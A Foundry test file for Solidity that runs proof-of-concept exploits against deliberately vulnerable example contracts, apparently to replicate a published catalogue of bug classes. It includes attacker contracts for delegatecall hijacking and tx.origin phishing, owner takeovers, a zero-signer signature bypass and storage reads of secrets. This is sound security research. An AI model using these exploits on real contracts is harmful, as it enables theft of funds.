// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

// PoCs for the 15 DLT minimal working examples, used exactly as published
// (files copied byte-for-byte from the DLT replication repository into src/dlt).
// Naming: test_<file>_exploit = the attack succeeds;
//         test_<file>_notExploitable = the example cannot be exploited as written.

import "forge-std/Test.sol";
import {Example as ArbitraryTo} from "../../src/dlt/delegatecall/arbitrary_to.sol";
import {Example as DosGas} from "../../src/dlt/gas/dos_gas.sol";
import {Derived as ReInherit} from "../../src/dlt/initialization/re_inherit.sol";
import {Example as ReInitialized} from "../../src/dlt/initialization/re_initialized.sol";
import {Example as Uninitialized} from "../../src/dlt/initialization/uninitialized.sol";
import {Example as IncorrectGuard} from "../../src/dlt/misapplied/incorrect_guard.sol";
import {Example as MissingRevert} from "../../src/dlt/misapplied/missing_revert.sol";
import {Example as MissingGuard} from "../../src/dlt/missing/missing_guard.sol";
import {Example as Replay} from "../../src/dlt/signature/replay.sol";
import {Example as TxAsSender} from "../../src/dlt/tx_origin/tx_as_sender.sol";
import {Example as TxAuthorization} from "../../src/dlt/tx_origin/tx_authorization.sol";
import {Example as FunctionVisibility} from "../../src/dlt/visibility/function_visibility.sol";
import {SecretStore} from "../../src/dlt/visibility/variable_visibility.sol";

// ---------- attacker helpers ----------
contract DelegateHijack {
    address public owner; // same slot 0 as the victim
    function delegate(address) external payable { owner = msg.sender; }
}

contract TxOriginPhisher {
    TxAsSender public token;
    TxAuthorization public vault;
    constructor(TxAsSender t, TxAuthorization v) { token = t; vault = v; }
    // the victim is lured into calling this function
    function claimAirdrop(uint256 amount) external { token.transferTo(address(this), amount); }
    function claimReward() external { vault.withdraw(); }
    receive() external payable {}
}

interface IWrongCtor { function MyContrac(address) external; }
interface IWallet04 { function initWallet(address) external; function withdraw() external; }

contract V1Poc is Test {
    address alice = makeAddr("alice");     // legitimate owner / user
    address attacker = makeAddr("attacker");

    function _slotAddr(address c, uint256 slot) internal view returns (address) {
        return address(uint160(uint256(vm.load(c, bytes32(slot)))));
    }

    // B.6.2 delegatecall to user-supplied address
    function test_arbitrary_to_exploit() public {
        ArbitraryTo v = new ArbitraryTo(alice);
        DelegateHijack h = new DelegateHijack();
        vm.prank(attacker);
        v.delegate(address(h));
        assertEq(v.owner(), attacker);
    }

    // B.6.1 calldata forwarded with delegatecall (Solidity 0.4.22)
    // `function fallback()` is an ordinary function in 0.4, and the forwarded
    // selector fallback() does not exist in WalletLibrary, which has no fallback:
    // every forwarded call reverts, and initWallet cannot be reached through Proxy.
    function test_forward_msg_data_notExploitable() public {
        address lib = deployCode("forward_msg_data.sol:WalletLibrary");
        address proxy = deployCode("forward_msg_data.sol:Proxy", abi.encode(lib));
        vm.startPrank(attacker);
        (bool ok,) = proxy.call(abi.encodeWithSignature("fallback()"));
        assertFalse(ok);
        vm.expectRevert();
        IWallet04(proxy).initWallet(attacker);
        vm.stopPrank();
    }

    // B.7 gas-induced: addMember calls the public grantRole, which requires the
    // admin of `role` (DEFAULT_ADMIN_ROLE) that nobody holds: it always reverts,
    // so the members array can never grow and revokeAll cannot be blocked.
    function test_dos_gas_notExploitable() public {
        vm.prank(alice);
        DosGas v = new DosGas();
        bytes32 role = v.ROLEADDER_ROLE();
        vm.prank(alice);
        vm.expectRevert();
        v.addMember(attacker, role);
    }

    // B.4.3 re-initialization through inherited initializer
    function test_re_inherit_exploit() public {
        ReInherit v = new ReInherit();
        v.initializeDerived(100, alice);
        vm.prank(attacker);
        v.initialize(attacker);
        assertEq(_slotAddr(address(v), 0), attacker);
    }

    // B.4.2 re-initialization
    function test_re_initialized_exploit() public {
        ReInitialized v = new ReInitialized();
        v.initialize(alice);
        vm.prank(attacker);
        v.initialize(attacker);
        assertEq(v.owner(), attacker);
    }

    // B.4.1 uninitialized: owner stays address(0), so require(msg.sender == owner)
    // fails for every caller; the example is locked rather than exploitable.
    function test_uninitialized_notExploitable() public {
        Uninitialized v = new Uninitialized(alice);
        vm.prank(attacker);
        vm.expectRevert();
        v.setOwner(attacker);
        vm.prank(alice);
        vm.expectRevert();
        v.setOwner(alice);
    }

    // B.4.4 constructor misnaming (Solidity 0.4.22)
    function test_wrong_constructor_exploit() public {
        address v = deployCode("wrong_constructor.sol:MyContract");
        vm.prank(attacker);
        IWrongCtor(v).MyContrac(attacker);
        assertEq(_slotAddr(v, 0), attacker);
    }

    // B.1.2 incorrect logical condition
    function test_incorrect_guard_exploit() public {
        IncorrectGuard v = new IncorrectGuard();
        vm.prank(attacker);
        v.privileged();
        assertEq(_slotAddr(address(v), 0), attacker);
    }

    // B.1.2 missing revert in conditional branch
    function test_missing_revert_exploit() public {
        MissingRevert v = new MissingRevert();
        vm.prank(alice);
        v.privileged(); // alice becomes owner
        vm.prank(attacker);
        v.privileged();
        assertEq(_slotAddr(address(v), 0), attacker);
    }

    // B.1.1 missing authorization guard
    function test_missing_guard_exploit() public {
        MissingGuard v = new MissingGuard(alice);
        vm.prank(attacker);
        v.privileged();
        assertEq(_slotAddr(address(v), 0), attacker);
    }

    // B.5 signature: owner is never set, so ecrecover's address(0) on an invalid
    // signature passes the check. The intended replay of a genuine owner signature
    // cannot be shown, because no owner can exist. The contract also has no payable
    // entry point; the balance is forced here (as selfdestruct could do).
    function test_replay_exploit_via_zero_signer() public {
        Replay v = new Replay();
        vm.deal(address(v), 3 ether);
        vm.startPrank(attacker);
        v.payWithSig(attacker, 1 ether, bytes32(0), 0, bytes32(0), bytes32(0));
        v.payWithSig(attacker, 1 ether, bytes32(0), 0, bytes32(0), bytes32(0)); // repeated
        vm.stopPrank();
        assertEq(attacker.balance, 2 ether);
    }

    // B.2.2 tx.origin used as the debited account
    function test_tx_as_sender_exploit() public {
        vm.prank(alice);
        TxAsSender t = new TxAsSender(1000);
        TxOriginPhisher p = new TxOriginPhisher(t, TxAuthorization(payable(address(0))));
        vm.prank(alice, alice); // alice calls the phishing contract
        p.claimAirdrop(1000);
        assertEq(t.balances(address(p)), 1000);
        assertEq(t.balances(alice), 0);
    }

    // B.2.1 authorization via tx.origin (balance forced: no payable entry point)
    function test_tx_authorization_exploit() public {
        vm.prank(alice);
        TxAuthorization v = new TxAuthorization();
        vm.deal(address(v), 5 ether);
        TxOriginPhisher p = new TxOriginPhisher(TxAsSender(address(0)), v);
        vm.prank(alice, alice);
        p.claimReward();
        assertEq(address(p).balance, 5 ether);
    }

    // B.3.2 wrong function visibility (public initializer)
    function test_function_visibility_exploit() public {
        FunctionVisibility v = new FunctionVisibility(alice);
        v.initialize(alice);
        vm.prank(attacker);
        v.initialize(attacker);
        assertEq(_slotAddr(address(v), 0), attacker);
    }

    // B.3.1 state variable visibility: the secret is read from storage; this works
    // equally if secretNum were private (storage is public off-chain).
    function test_variable_visibility_exploit() public {
        SecretStore v = new SecretStore();
        vm.deal(address(v), 1 ether);
        uint256 secret = uint256(vm.load(address(v), bytes32(uint256(0))));
        vm.prank(attacker);
        v.guess(secret);
        assertEq(attacker.balance, 1000);
    }
}
